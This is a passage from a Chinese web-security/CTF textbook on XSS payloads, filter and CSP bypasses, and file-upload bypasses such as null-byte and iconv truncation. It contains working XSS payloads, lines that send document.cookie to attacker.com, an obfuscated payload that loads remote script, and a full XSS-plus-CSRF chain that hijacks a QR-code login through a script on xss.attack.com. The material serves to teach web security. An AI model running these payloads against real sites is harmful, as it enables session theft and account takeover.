### 2.3.3 XSS 技巧

#### 2.3.3.1 可用于 XSS 的标签

基本上所有标签都可以使用"on"事件来触发恶意代码，例如：

```html
<h1 onmousemove="alert('moved!')">this is a title</h1>
```

效果如图 2.74 所示。

![](img/506531_1_En_2_Fig74_HTML.png)

图 2.74

结果

另一个常用的是"img"标签，效果如图 2.75 所示。

![](img/506531_1_En_2_Fig75_HTML.png)

图 2.75

结果

```html
<img src=x onerror="alert('error')" />
```

由于网页上没有路径为"/x"的图片，会加载出错，触发"onerror"事件并执行代码。

其他常见标签如下：

```html
<script src="http://attacker.com/a.js"></script>
<script>alert(1)</script>
<link rel="import" href="http://attacker.com/1.html">
<iframe src="javascript:alert(1)"></iframe>
<a href="javascript:alert(1)">click</a>
<svg/onload=alert(1)>
```

#### 2.3.3.2 利用 HTML5 特性的 XSS

HTML5 的一些特性可以参考网站"[`html5sec.org/`](http://html5sec.org/)"。许多标签的"on"事件触发需要交互，例如鼠标悬停和点击，代码如下：

```html
<input onfocus=write(1) autofocus>
```

"input"标签的"autofocus"属性会自动将光标聚焦到这里，无需交互即可触发"onfocus"事件。两个 input 标签竞争焦点，当焦点在另一个"input"标签上时，前一个会触发"blur"事件。例如：

```html
<input onblur=write(1) autofocus>
<input autofocus>
```

#### 2.3.3.3 伪协议与 XSS

通常，我们在浏览器中使用 HTTP/HTTPS 协议访问网站，但在一个页面中，当鼠标悬停在超链接上时，我们总会看到这个链接："javascript:void(0)"，这实际上是使用 JavaScript 伪协议实现的。如果你手动点击，或者当页面上的 JavaScript 执行跳转到 JavaScript 伪协议时，浏览器不会带我们访问这个地址，而是将"javascript:"后的内容视为 JavaScript 代码，直接在当前页面执行。所以，对于这样的标签：

```html
<a href="javascript:alert(1)">click</a>
```

当你点击这个标签时，它不会跳转到其他网页，而是直接在当前页面执行"alert(1)"。除了直接用"a"标签点击，还有很多其他方式可以触发 JavaScript 协议。



例如，当使用 JavaScript 跳转到其他页面时，也可以使用 JavaScript 伪协议触发跳转。代码如下：

```html
<script type="text/javascript">location.href="javascript:alert(document.domain)";</script>
```

因此，如果在某些登录/注销业务中存在这样的代码：

```html
<!DOCTYPE html><html><head><title>logout</title></head><body><script type="text/javascript">function getUrlParam(name) {var reg = new RegExp("(^|&)" + name + "=([^&]*)(&|$)");var r = window.location.search.substr(1).match(reg);if (r != null)return decodeURI(r[2]);return null;}var jumpurl = getUrlParam("jumpurl");document.location.href=jumpurl;</script></body></html>
```

跳转地址是可控的，我们可以将跳转地址控制为 JavaScript 伪协议，从而实现 XSS 攻击，如图 2.76 所示。

![Fig. 2.76](img/506531_1_En_2_Fig76_HTML.png)

Fig. 2.76

结果

此外，“iframe”标签和“form”标签也支持 JavaScript 伪协议。感兴趣的读者可以自行尝试以下内容。区别在于，“iframe”标签无需交互即可触发，而“form”标签需要在表单提交时触发。

```html
<iframe src="javascript:alert(1)"></iframe><form action="javascript:alert(1)"></form>
```

除了 JavaScript 伪协议，在“iframe”标签中还有其他伪协议可以实现类似效果。例如，“data”伪协议：

```html
<iframe src = "data:text/html;base64,PHNjcmlwdD5hbGVydCgieHNzIik8L3NjcmlwdD4="></iframe>
```

### 4. 二次渲染导致的 XSS

Flask 的 `jinja2` 等后端语言，如果使用不当，可能会出现模板注入，前端也可能因此形成 XSS。例如，在 AngularJS 中：

```php
<?php$template = "Hello {{name}}".$_GET['t'];?>
<!DOCTYPE html><html><head><meta charset="utf-8"><script src="https://cdn.staticfile.org/angular.js/1.4.6/angular.min.js"></script></head><body><div ng-app=""><p>name : <input type="text" ng-model="name"></p><h1><?=$template?></h1></div></body></html>
```

上述代码会将参数“t”直接输出到 AngularJS 模板中。当我们访问该页面时，JavaScript 会解析模板中的代码，从而导致前端模板注入。AngularJS 引擎会解析表达式“3*3”并打印结果，如图 2.77 所示。

![Fig. 2.77](img/506531_1_En_2_Fig77_HTML.png)

Fig. 2.77

结果

利用沙箱逃逸漏洞，我们可以达到执行任意 JavaScript 代码的目的。这种 XSS 是由于前端对部分输出进行了二次渲染，因此不具备“script”标签的特征，也不会被浏览器随意拦截，如图 2.78 所示。

![Fig. 2.78](img/506531_1_En_2_Fig78_HTML.png)

Fig. 2.78

结果

*   参考：[`portswigger.net/blog/XSS-without-html-client-side-template-injection-with-angularjs。`](https://portswigger.net/blog/XSS-without-html-client-side-template-injection-with-angularjs%25E3%2580%2582)

#### 2.3.3 XSS 过滤与绕过

过滤分为两个层面：WAF 层和代码层。WAF（Web 应用防火墙）层通常位于代码之外，是主机用于过滤 HTTP 请求的拦截器。代码层则直接在代码中实现用户输入过滤，或引用第三方代码来过滤用户输入。

JavaScript 非常灵活，因此对于普通的正则匹配、字符串比较，很难拦截 XSS 漏洞。通常，过滤存在多种场景。

##### 1. 富文本过滤

在发送邮件、撰写博客等场景中，标签是必不可少的。例如，需要 HTML 标签来嵌入超链接和图片。如果使用黑名单进行标签过滤，难免会有遗漏。我们可以找出未被过滤的标签，进行绕过。

我们也可以使用模糊测试来测试过滤是否存在缺陷。例如，在直接将“script”替换为空的过滤方法中，可以使用双重形式“<scrscriptipt>”来绕过过滤，或者在未考虑大小写的情况下，可以通过改变大小写来绕过 script 标签。参见图 2.79。

![Fig. 2.79](img/506531_1_En_2_Fig79_HTML.png)

Fig. 2.79

结果

```php
<?phpfunction filter($payload) {$data = str_replace("script", "", $payload);return $data;}$name = filter($_GET["name"]);echo "hello $name";?>
```

错误的过滤方法甚至可以帮助我们绕过浏览器的 XSS 过滤器。

##### 2. 在属性中输出

如果没有对“<”或“>”进行过滤，我们可以直接引入新标签，或引入标签事件，如 `onload`、`onmousemove` 等。当语句输出到标签事件的位置时，我们可以通过对 payload 进行 HTML 编码来绕过检测，如图 2.80 所示。

![Fig. 2.80](img/506531_1_En_2_Fig80_HTML.png)

Fig. 2.80

对 payload 进行 HTML 编码

使用 burpsuite 对 payload 进行实体编码：

```html
<img src=x onerror="&#x61;&#x6c;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;" />
```

打开浏览器即可触发，如图 2.81 所示。

![Fig. 2.81](img/506531_1_En_2_Fig81_HTML.png)

Fig. 2.81

结果

能够触发 XSS 与浏览器渲染页面的顺序有关。我们的 payload 位于标签属性中。在触发事件之前，浏览器已经对 payload 进行了一次解码，即从实体编码转换为常规数据。

如果过滤 JavaScript 函数，例如过滤“eval(”等字符组合，可以通过以下方式绕过：

```javascript
aaa=eval;aaa("evil code");
```

由于 JavaScript 非常灵活，通过黑名单过滤 XSS 攻击非常困难。

##### 3. 在 JavaScript 变量中输出

通过闭合 JavaScript 语句，我们的攻击语句将会逃逸。

有经验的开发者可能会对引号进行编码或转义以防止 XSS。然而，在某些特殊场景下，XSS 仍然可能形成。例如，对于以下两个输入注入：

```sql
SELECT * FROM users WHERE name = 'input1' and pass = 'input2'
```

如果只过滤了单引号而没有考虑“\\”，语句中的第二个单引号将被转义，从而使第一个单引号和第三个单引号闭合，攻击语句将会逃逸：

```sql
SELECT * FROM users WHERE name = '\' and pass = 'union select xxxxx#'
```

在 XSS 中也存在类似的场景。例如：




```php
$name = $_GET['name'];
$name = htmlentities($name, ENT_QUOTES);
$address = $_GET['addr'];
$address = htmlentities($address, ENT_QUOTES);
?>
<!DOCTYPE html>
<html>
<head>
<meta charset="gb18030">
<title></title>
</head>
<body>
<script type="text/javascript">
var url = 'http://nu1l.com/?name=<?=$name?>'+'&<?=$address?>';
</script>
</body>
</html>
```

这里有两个输入点和两个输出点。如果你输入引号，它会被编码为 HTML 的实体字符，但`htmlentities`函数无法过滤`\`，因此我们可以使用`\`来让攻击语句逃逸，如图 2.82 所示。

![](img/506531_1_En_2_Fig82_HTML.png)

图 2.82

结果

在`name`参数的末尾输入`\`，在`addr`参数处闭合之前的 JavaScript 语句，并同时插入恶意代码。此外，你可以使用`eval(window.name)`来引入恶意代码，或在 JavaScript 中使用`String.fromCharCode`来避免使用被过滤的字符，例如引号。

再介绍几个技巧，如图 2.83 所示。如果载荷隐藏在`location.hash`中，URL 中`#`之后的字符不会被发送到服务器，因此不会被服务器过滤。

![](img/506531_1_En_2_Fig83_HTML.png)

图 2.83

结果

如图 2.84 所示，在 JavaScript 中，反引号可以直接用作字符串界定符。

![](img/506531_1_En_2_Fig84_HTML.png)

图 2.84

结果

## 4. CSP 过滤与绕过

我们参考[`developer.mozilla.org/zh-CN/docs/Web/HTTP/CSP`](https://developer.mozilla.org/zh-CN/docs/Web/HTTP/CSP)来介绍 CSP。

CSP（内容安全策略）是一个额外的安全层，用于检测和削弱某些类型的攻击，包括跨站脚本（XSS）和数据注入攻击。无论是数据窃取、网站内容污染，还是恶意软件分发，这些攻击都是主要手段。

CSP 被设计为完全向后兼容。不支持 CSP 的浏览器也可以与实现了 CSP 的服务器正常工作，不支持 CSP 的浏览器会忽略它并正常运行，默认的 Web 内容使用标准的同源策略。如果网站不提供 CSP 头，浏览器也会使用标准的同源策略。

为了使 CSP 生效，我们需要配置 Web 服务器返回`Content-Security-Policy` HTTP 头（有时也称为`X-Content-Security-Policy`头，这是旧版本，因此无需指定）。此外，也可以使用`<meta>`元素来配置策略。

从之前的过滤绕过中也可以看出，XSS 防御绝非易事，CSP 应运而生。CSP 策略可以看作是浏览器渲染页面和执行 JavaScript 时需要遵守的一些额外规则，以防止 XSS。此规则在浏览器层执行，你只需配置服务器返回`Content-Security-Policy`头即可。例如：

```php
<?php
header('Content-Security-Policy: script-src *.baidu.com');
?>
```

这段代码将规定，此页面引用的 JavaScript 文件只允许来自百度的子域名，任何其他方式的 JavaScript 执行都将被拦截，包括页面自身`script`标签中的代码。如果引用了不受信任域名的 JavaScript 文件，浏览器的控制台界面（按 F12 打开控制台）会报错，如图 2.85 所示。

![](img/506531_1_En_2_Fig85_HTML.png)

图 2.85

浏览器控制台界面会报错

CSP 规则如表 2.1 所示。

表 2.1

CSP 规则

| 指令 | 说明 |
| --- | --- |
| `default-src` | 定义获取资源的默认策略 |
| `connect-src` | 适用于 AJAX、WebSocket、`fetch()`、`<a ping>`或`EventSource` |
| `font-src` | 定义字体资源的有效来源 |
| `frame-src` | 定义加载框架的有效来源 |
| `img-src` | 定义图片的有效来源 |
| `media-src` | 定义音频和视频的有效来源，例如 HTML5 `<audio>`、`<video>`元素 |
| `object-src` | 定义插件的有效来源，例如`<object>`、`<embed>`或`<applet>` |
| `script-src` | 定义 JavaScript 的有效来源 |
| `style-src` | 定义样式表或 CSS 的有效来源 |
| `sandbox` | 为请求的资源启用沙箱，类似于`iframe`的 sandbox 属性 |
| `report-uri` | 指示浏览器将策略失败的报告 POST 到此 URI |

表中的每条规则对应浏览器请求的某个部分。例如，`default-src`指令定义了那些未被更精确指令指定的安全策略，可以理解为页面所有请求的默认策略；`script-src`可以指定允许加载的 JavaScript 资源文件的来源。读者可以自行学习其余规则的含义。

在 CSP 规则的设置中，`*`可以用作通配符。例如，`*.baidu.com`指允许加载百度所有子域名的 JavaScript 资源文件；它还支持指定特定的协议和路径，例如`Content-Security-Policy: script-src http://*.baidu.com/js/`指定了特定的协议和路径。

此外，`script-src`还支持指定关键字。常用关键字如下：

*   `none`：禁止加载所有资源。
*   `self`：允许加载同源的资源文件。
*   `unsafe-inline`：允许直接在页面中执行内嵌的 JavaScript 代码。
*   `unsafe-eval`：允许使用`eval()`等方法通过字符串创建代码。

所有关键字都需要用单引号包裹。如果 CSP 规则中有多个值，用空格分隔；如果有多条指令，用`;`分隔。例如：`Content-Security-Policy: default-src 'self'; script-src 'self' *.baidu.com`

## 5. 常见场景及其绕过

CSP 规则有很多，这里只举一个简单的例子，其他相关规则和绕过方法读者可以自行查阅相关资料。例如，对于`script-src 'self'`，`self`对应的 CSP 规则允许加载本地文件，我们可以通过本站点上一个可控的链接写入恶意内容，例如文件上传和 JSONP 接口。例如：

```php
<?php
header("Content-Security-Policy: script-src 'self'");
$jsurl = $_GET['url'];
$jsurl = addslashes($jsurl);
?>
<!DOCTYPE html>
<html>
<head>
<title>bypass csp</title>
</head>
<body>
<script type="text/javascript" src="<?=$jsurl?>"></script>
</body>
</html>
```

请注意，如果这是一个图片上传接口，即访问上传资源时返回的`Content-Type`类似`image/png`，它会被浏览器拒绝。

假设上传了一个`a.xxxxx`文件，该文件通过 URL 的 GET 参数被引入到`script`标签的`src`属性中。此时返回的`Content-type`是`text/plain`，分析结果如图 2.86 所示。

![](img/506531_1_En_2_Fig86_HTML.png)

图 2.86

结果




此外，我们可以使用 JSONP 命令进行绕过。假设存在一个 JSONP 接口（参见图 2.87），我们可以通过该 JSONP 接口引入符合 JavaScript 语法的代码，如图 2.88 所示。

![](img/506531_1_En_2_Fig87_HTML.png)

图 2.87

结果

![](img/506531_1_En_2_Fig88_HTML.png)

图 2.88

结果

如果 JSONP 接口位于白名单域名中，你可以通过修改回调参数将恶意代码注入页面，并在触发点页面引入构造好的链接，如图 2.89 所示。

![](img/506531_1_En_2_Fig89_HTML.png)

图 2.89

结果

其他常见的绕过方法如下：

`<link rel="prefetch" href="http://baidu.com">` H5 预加载，仅受 Google Chrome 支持
`<link rel="dns-prefetch" href="http://baidu.com">` DNS 预加载

当传出数据有限时，可以使用 JavaScript 动态生成链接标签，并将数据传输到我们的服务器，例如通过 GET 参数携带 cookie：

`<link rel="prefetch" href="http://attacker.com/?cookie=xxxx">`

还有利用页面跳转的方式，包括 a 标签的跳转、location 变量赋值的跳转以及 meta 标签的跳转。例如，通过跳转带出数据：

`location.href="http://attacker.com/?c="+escape(document.cookie)`

### 2.3.4 XSS 绕过案例

CTF 中的 XSS 挑战通常使用 XSS 机器人模拟用户从后台访问链接，然后触发答题者构造的 XSS，并读取挑战设计者隐藏在机器人浏览器中的 flag。flag 通常位于机器人浏览器的 cookie 中，或者存在于只有机器人身份才能访问的路径中。除了 CTF 挑战，现实中也存在相关的 XSS 漏洞。在第二个例子中，我将讲解一个我自己挖掘的 XSS 漏洞案例。

1.  0CTF 2017 复杂 XSS

题目中有两个域名`government.vip`和`admin.government.vip`，如图 2.90 所示。

![](img/506531_1_En_2_Fig90_HTML.png)

图 2.90

任务页面

挑战提示：`http://admin.government.vip:8000`。经过测试，我们发现可以在`government.vip`中输入任意 HTML 来触发 BOT，这意味着机器人可以在`government.vip`域中执行任何 JavaScript 代码。进一步探索发现：

*   <1> 你需要以管理员身份向`http://admin.government.vip:8000/upload`接口上传文件才能获取 flag。

*   <2> `http://admin.government.vip:8000`存在 XSS，用户 cookie 中的用户名会直接显示在 HTML 内容中，如图 2.91 所示。

*   <3> `http://admin.government.vip:8000/`存在过滤，许多功能已被删除。你需要找到绕过的方法才能传输数据。过滤部分如下：

```
delete window.Function;delete window.eval;delete window.alert;delete window.XMLHttpRequest;delete window.Proxy;delete window.Image;delete window.postMessage;
```

![](img/506531_1_En_2_Fig91_HTML.png)

图 2.91

任务页面

根据获得的信息，我们可以整理思路。利用`government.vip`根域的 XSS，将攻击 admin 子域的代码写入 Cookie，并将 Cookie 的有效域设置为所有子域（所有子域都可以访问此 Cookie）。设置好 cookie 后，引导用户访问打印 cookie 的页面，使机器人触发 admin 子域中的 XSS，并在触发后利用 XSS 在 admin 子域中创建一个新的 iframe 页面，从而绕过页面的功能限制，读取管理员上传页面的 HTML 源代码，最后构造上传包利用 XSS 触发上传，并在获取 flag 后发送给攻击者。

首先，触发根域中的 XSS 内容：

```html
<script>function setCookie(name, value, seconds) {seconds = seconds || 0; // 设置秒数或 0，与 php 不同 var expires = ""; if (seconds != 0 ) { // 设置 cookie 过期时间 var date = new Date();date.setTime(date.getTime()+(seconds*1000));expires = ";expires="+date.toGMTString();}document.cookie = name+"="+value+expires+"; path=/;domain=government.vip"; // 编码并赋值 }setCookie('username','<iframe src=\'javascript:eval(String.fromCharCode(118,97, 114, 32, 115, 115, 115, 61, 100, 111, 99, 117, 109, 101, 110, 116, 46, 99,114, 101, 97, 116, 101, 69, 108, 101, 109, 101, 110, 116, 40, 34, 115, 99,114, 105, 112, 116, 34, 41, 59, 115, 115, 115, 46, 115, 114, 99, 61, 34, 104,116, 116, 112, 58, 47, 47, 119, 97, 121, 46, 110, 117, 112, 116, 122, 106, 46,99, 110, 47, 98, 97, 105, 100, 117, 47, 120, 115, 115, 46, 106, 115, 34, 59,100, 111, 99, 117, 109, 101, 110, 116, 46, 98, 111, 100, 121, 46, 97, 112,112, 101, 110, 100, 67, 104, 105, 108, 100, 40, 115, 115, 115, 41, 59))\'></iframe>',1000);var ifm = document.createElement('iframe');ifm.src = 'http://admin.government.vip:8000/';document.body.appendChild(ifm);</script>
```

将 payload 设置到 Cookie 中，然后引导机器人访问 admin 子域。恶意代码可以使用两次。第一次是读取管理员上传文件的 HTML。读取到的上传页面如图 2.92 所示。

![](img/506531_1_En_2_Fig92_HTML.png)

图 2.92

文件的 HTML

读取源代码后，修改 payload 结构，使用 JavaScript 上传文件代码，上传成功后将页面发送到自己的服务器。最后，服务器收到包含 flag 的请求，如图 2.93 所示。flag 位于上传文件的响应中。

![](img/506531_1_En_2_Fig93_HTML.png)

图 2.93

获取 flag

2.  某互联网公司的 XSS

`passport.example.com`和`wappass.example.com`是该公司的通行证相关域名，负责用户的通行证相关任务。例如，携带 token 跳转到其他子域进行授权登录。`wappass`子域负责二维码登录相关功能，可以在此域中修改密码。

过去曾发现一些 URL 未被严格检查，导致存在通过 XXUSS 重定向到第三方域的安全问题。XXUSS 曾是他们公司唯一的通行证（HTTP Only Cookie）。自某次修复后，携带通行证跳转的漏洞似乎已被完全修复。对域名的验证极其严格，但仍有利用的可能性，例如找到白名单子域的 XSS 或带出 referer 页面：

*   [`​passport.​example.​com/​v3/​login/​api/​auth/​?​return_​type=​5&​amp;tpl=​bp&​amp;u=​http://​qianbao.​example.​com`](https://passport.example.com/v3/login/api/auth/?return_type=5&amp%3Btpl=bp&amp%3Bu=http://qianbao.example.com)

该公司的跨域授权 URL 是上述 URL，包含多个参数：`return type`指授权类型，可以是 302 跳转或表单；"tpl"参数指本次跳转到的具体服务，是服务名称的缩写；`u`参数是该服务对应的授权 URL。

经过测试发现，302 跳转是直接重定向到带有通行证的 302 子域；表单返回一个自动提交的表单，action 是子域，参数是认证参数。



这次的问题出在表单跳转上。如上所述，`u` 参数中的域名验证非常严格，但协议名验证并不严格。例如：

*   `https://passport.example.com/v3/login/api/auth/?return_type=5&tpl=bp&u=xxxxxxxxxxxx://qianbao.example.com`

这样的协议名可以正确返回响应头，但它是通过 302 跳转的链接。如果不是合法的 HTTP(S)协议，浏览器将不会接受该链接，因此像这样：

*   `https://passport.example.com/v3/login/api/auth/?return_type=5&tpl=bp&u=javascript:alert(1)`

URL 是不可能弹出的。以上都是已知的情况。然而，如果 JavaScript 中存在这样的 URL，就可以被攻击：`<script>document.location.href="javascript:alert(1)";</script>`

在浏览器中，如果 JavaScript 调用了"javascript:"伪协议，以下语句将直接作为当前页面上的脚本执行，类似以下的代码也是可能的。

`<a href="javascript:alert">click me`

只要点击它，就能触发相应的脚本，然后我似乎看到了一个攻击载荷：

`<script>document.location.href="javascript://www.example.com/%250aalert(1)";</script>`

这样的载荷仍然可以执行，因为在 JavaScript 中"//"表示注释。攻击语句通过下面的"%0a"换行符运行到第二行，避开了这个注释字符。看起来只要是 JavaScript 类型的跳转，就能触发 JavaScript 伪协议？表单是否也可以被视为一种为 JavaScript 跳转携带数据的方式？

测试代码如下，结果如图 2.94 所示。

![图 2.94 结果](img/506531_1_En_2_Fig94_HTML.png)

```html
<form action="javascript:alert(1)" method="POST" id="xss"></form>
<script>document.getElementById("xss").submit();</script>
```

结果如预期弹出。换句话说，只要表单自动提交，如果`action`中的协议和 URL 后半部分可控，你就会得到一个 XSS。此时，之前的组合修复并非一个完整的漏洞："JavaScript 类型重定向，域名不可控，但协议和 URL 可控"，那么你将获得公司登录域的 XSS，如图 2.95 所示。

![图 2.95 结果](img/506531_1_En_2_Fig95_HTML.png)

这样，URL 验证就通过了，如图 2.96 所示，XSS 代码成功执行。

![图 2.96 结果](img/506531_1_En_2_Fig96_HTML.png)

至此，我们获得了公司登录域的 XSS，可以绕过浏览器的过滤并"杀死"各种浏览器。如前所述，公司的二维码登录功能是在此域中实现的。那么我们获得这个 XSS 后，就可以对用户进行 CSRF 攻击，使得当用户访问我们的恶意页面时，相当于扫描并确认了登录二维码。

诱导用户访问的页面内容，代码如下：

```html
<iframe src="https://wappass.example.com/v3/login/api/auth/?return_type=4&tpl=bp&u=javascript%3A//example.com/%250aeval(window.name)&notjump=1" name="document.write('<script src=https://apps.xxxx.com/libs/jquery/2.1.4/jquery.min.js></script>');document.write('<script src=https://xss.attack.com/xxx/attack.php?sign=<?php echo $_GET[sign];?>></script>');" style="display:none"></iframe>
```

`attack.php`的内容如下：

```php
$.get('https://wappass.example.com/wp/?qrlogin&t=1526233652&error=0&sign=<?php echo $_GET[sign];?>&cmd=login&lp=pc&tpl=mn&uaonly=&client_id=&adapter=3&traceid=&liveAbility=1&credentialKey=1&deliverParams=1&suppcheck=1&scanface=1&support_photo=1',function(data) {token = data.match(/token: '([\w]+)'/)[1];sign = data.match(/sign: '([\w]+)'/)[1];// alert(token+sign);$.post("https://wappass.example.com/wp/?qrlogin&v=1526234914892",{"token":token,"sign":sign,"authsid":"","tpl":"mn","lp":"pc","traceid":""});});
```

以上代码是最终使用的载荷。当用户访问此网页时，将触发 XSS，并使用 CSRF 攻击方法自动授权攻击者打开的二维码登录页面。

授权完成后，攻击者可以在浏览器中登录受害者的账户，然后以对方的身份浏览各种服务。

## 2.4 文件上传漏洞

文件上传在 Web 服务中非常常见，例如用户上传头像、在撰写文章时上传图片等。在实现文件上传时，如果后端没有妥善处理用户上传的文件，会导致非常严重的安全问题，例如上传恶意木马或垃圾文件到服务器。由于其类别众多，本节主要介绍 PHP 中一些常见的上传问题。

### 2.4.1 基本文件上传漏洞

图 2.97 是一个基本的 PHP 上传代码，但存在文件上传漏洞。PHP 文件上传通常使用`move_uploaded_file`方法和`$_FILES`变量实现。图中的代码直接使用用户上传文件的文件名作为服务器中保存的文件名，这将导致任意文件上传漏洞。因此，可以上传恶意的 PHP 脚本文件到服务器（见图 2.98）。

![图 2.97 PHP 上传代码](img/506531_1_En_2_Fig97_HTML.png)

![图 2.98 结果](img/506531_1_En_2_Fig98_HTML.png)

### 2.4.2 截断绕过上传限制

#### 2.4.2.1 "00"截断

"00"截断是绕过上传限制的一种常见方式。在 C 语言中，"\0"是字符串的结尾。如果用户能传入"\0"，就可以被截断。

使用 00 截断绕过上传限制适用于以下场景：后端首先获取用户上传文件的文件名，例如"x.php\00.jpg"，然后根据文件名获取实际后缀"jpg"；通过后缀的白名单检查后，最后在保存文件时截断文件名，上传的文件就是"x.php"。

PHP 的底层代码是 C 语言，所以存在这个问题。但是，当 PHP 使用`$_FILES`实现文件上传时，不存在"00"截断绕过上传限制的问题，因为 PHP 在注册`$_FILES`全局变量时已经进行了截断。上传名为"x.php\00.jpg"的文件，注册到`$_FILES['name']`的变量值是"x.php"，根据此值获取的后缀是"php"，因此无法通过后缀的白名单检查，测试截图如图 2.99 所示（文件名包含不可见字符"\0"）。

![图 2.99 结果](img/506531_1_En_2_Fig99_HTML.png)

PHP 处理上传请求的部分调用栈如下：




`multipart_buffer_headers` `rfc1867.c:453`
`rfc1867_post_handler` `rfc1867.c:803`
`sapi_handle_post` `SAPI.c:174`
`php_default_treat_data` `php_variables.c:423`
`php_auto_globals_create_post` `php_variables.c:720`

在 `rfc1867_post_handle` 方法中调用 `multipart_buffer_headers` 方法，并通过处理 `mbuff` 上传包获取 `header` 结构：

```c
if (!multipart_buffer_headers(mbuff, &header)) {goto fileupload_done;}
```

`multipart_buffer_headers` 方法中存在以下代码：

```c
while ((line = get_line(self)) && line[0] != '\0') {/* add header to table */char *value = NULL;if (php_rfc1867_encoding_translation()) {self->input_encoding = zend_multibyte_encoding_detector((const unsigned char *) line,strlen(line), self->detect_order, self->detect_order_size);}/* space in the beginning means same header */if (!isspace(line[0])) {value = strchr(line, ':');}if (value) {if (buf_value.c && key) { /* new entry, add the old one to the list */smart_string_0(&buf_value);entry.key = key;entry.value = buf_value.c;zend_llist_add_element(header, &entry);buf_value.c = NULL;key = NULL;}*value = '\0';do {value++;} while (isspace(*value));key = estrdup(line);smart_string_appends(&buf_value, value);}else if (buf_value.c) { /* If no ':' on the line, add to previous line */smart_string_appends(&buf_value, line);}else {continue;}}if (buf_value.c && key) { /* add the last one to the list */smart_string_0(&buf_value);entry.key = key;entry.value = buf_value.c;zend_llist_add_element(header, &entry);}
```

从 `boundary` 逐行读取数据，并使用 `:` 分隔 `key` 和 `value`；处理 `filename` 时，`key` 取自 `Content-Disposition`，`value` 取自 `form-data; name="file";filename="a.php\0.jpg";`，然后执行以下代码：

```c
smart_string_appends(&buf_value, value)
```

`smart_string_appends` 是一个宏定义函数，等同于 `memcpy` 函数。当 `value` 被复制到 `&buf_value` 时，`\0` 会导致截断。截断后，将 `buf_value.c` 添加到 `entry`，然后通过 `zend_llist_add_element` 将 `entry` 添加到 `header` 结构。

```c
if ((cd = php_mime_get_hdr_value(header, "Content-Disposition"))) {char *pair = NULL;int end = 0;while (isspace(*cd)) {++cd;}while (*cd && (pair = getword(mbuff->input_encoding, &cd, ';'))) {char *key = NULL, *word = pair;while (isspace(*cd)) {++cd;}if (strchr(pair, '=')) {key = getword(mbuff->input_encoding, &pair, '=');}else if (!strcasecmp(key, "filename")) {if (filename) {efree(filename);}filename = getword_conf(mbuff->input_encoding, pair);if (mbuff->input_encoding && internal_encoding) {unsigned char *new_filename;size_t new_filename_len;if ((size_t)-1 != zend_multibyte_encoding_converter(&new_filename,&new_filename_len, (unsigned char *)filename, strlen(filename),internal_encoding, mbuff->input_encoding)) {efree(filename);filename = (char *)new_filename;}}}}}
```

用于注册 `$_FILES['name']` 的 `filename` 变量是从 `header` 结构中获取的，因此最终注册到 `$_FILES['name']` 的文件名是被截断的文件名。

在 Java 中，低于 `jdk7u40` 的版本存在 `00` 截断问题。`jdk7u40` 之后的版本，在上传和写入文件等操作期间会调用 `File` 的 `isInvalid()` 方法来确定文件名是否合法，即文件名不允许包含 `\0` 字符。如果文件名无效，将抛出异常以退出进程。

```java
final boolean isInvalid() {if (status == null) {status = (this.path.indexOf('\u0000') < 0) ? PathStatus.CHECKED : PathStatus.INVALID;}return status == PathStatus.INVALID;}
```

#### 2.4.2.2 字符集转换的截断

虽然 `$_FILES` 文件上传没有 `00` 截断绕过上传限制的问题，但在文件名进行字符集转换的场景中也可能发生截断绕过。PHP 在实现字符集转换时通常使用 `iconv()` 函数。UTF-8 单字节允许的字符范围是 0x00~0x7F。如果转换的字符不在此范围内，将导致 `PHP_ICONV_ERR_ILLEGAL_SEQ` 异常。发生 `PHP_ICONV_ERR_ILLEGAL_SEQ` 异常后，低版本的 PHP 将不再处理后续字符，从而导致截断问题，如图 2.100 所示。可以看出，当 PHP 版本低于 5.4 时，转换字符集会导致截断，但 5.4 及以上版本将返回 `false`。

![](img/506531_1_En_2_Fig100_HTML.png)

图 2.100

结果

如果 PHP 版本低于 5.4，并且 `out_buffer` 不为 NULL，则无论 `err` 的值如何，都可以正常返回，如图 2.101 所示。

![](img/506531_1_En_2_Fig101_HTML.png)

图 2.101

结果

当 PHP 版本为 5.4 及以上时，只有当 `err` 为 `PHP_ICONV_ERR_SUCCESS`（即成功转换）且 `out_buffer` 不为 NULL 时，才会正常返回，否则将返回 `FALSE`，如图 2.102 所示。

![](img/506531_1_En_2_Fig102_HTML.png)

图 2.102

执行过程

由转换字符集引起的截断适用于以下场景：首先，从后端获取上传的文件后缀。在后缀白名单检查之后，如果对文件名执行字符集转换操作，可能会出现安全问题。例如，可以上传图 2.103 中的文件 (x.php\x99.jpg)，最终保存的文件名为 `x.php`（见图 2.104）。实际案例可参考：[`​www.​yulegeyu.​com/​2019/​06/​18/​Metinfo6-Arbitrary-File-Upload-Via-Iconv-Truncate`](http://www.yulegeyu.com/2019/06/18/Metinfo6-Arbitrary-File-Upload-Via-Iconv-Truncate)

![](img/506531_1_En_2_Fig103_HTML.png)

图 2.103

PHP 代码

![](img/506531_1_En_2_Fig104_HTML.png)

图 2.104

结果

### 2.4.3 文件后缀黑名单验证绕过

文件后缀黑名单验证是创建一个后缀黑名单，在上传时检查文件后缀是否在黑名单中，如果在黑名单中则不进行操作，如果不在则上传，从而实现对上传文件的过滤。

#### 2.4.3.1 上传文件重命名

测试代码如图 2.105 所示。在文件名重命名场景中，只有文件后缀是可控的。通常使用一些更部分的、可以被解析的文件后缀来绕过黑名单限制。

![](img/506531_1_En_2_Fig105_HTML.png)

图 2.105

PHP 代码




PHP 常见的可执行后缀名有“php3”、“php5”、“phtml”、“pht”等。ASP 常见的可执行后缀名有“cdx”、“cer”、“asa”等。而 JSP 可以尝试“jspx”。参见图 2.106，当上传的 PHP 文件受到限制时，你可以通过上传“PHTML”文件来绕过，如图 2.107 和 2.108 所示。

![](img/506531_1_En_2_Fig106_HTML.png)

图 2.106

结果

![](img/506531_1_En_2_Fig107_HTML.jpg)

图 2.107

结果

![](img/506531_1_En_2_Fig108_HTML.png)

图 2.108

结果

不同环境中可解析的后缀名不同，因此你需要尝试更多后缀名。如果环境是 Windows 系统，你可以尝试“php”、“php::$DATA”、“php.”等；或者先上传“a.php:.jpg”，生成一个空的“a.php”文件，然后上传“a.ph<”来写入文件内容。在 Windows 环境中，文件名不区分大小写，而`in_array`函数区分大小写，因此你可以尝试修改后缀名的大小写来绕过黑名单。如果 Web 服务器配置了 SSI，你也可以尝试上传 SHTML、SHT 等文件。

#### 2.4.3.2 上传文件未被重命名

在上传文件未被重命名的场景中，除了寻找一些可以被解析的冷门文件后缀名外，你还可以通过上传“.htaccess”或“.user.ini”配置文件来绕过。

1.  上传“.htaccess”文件绕过黑名单

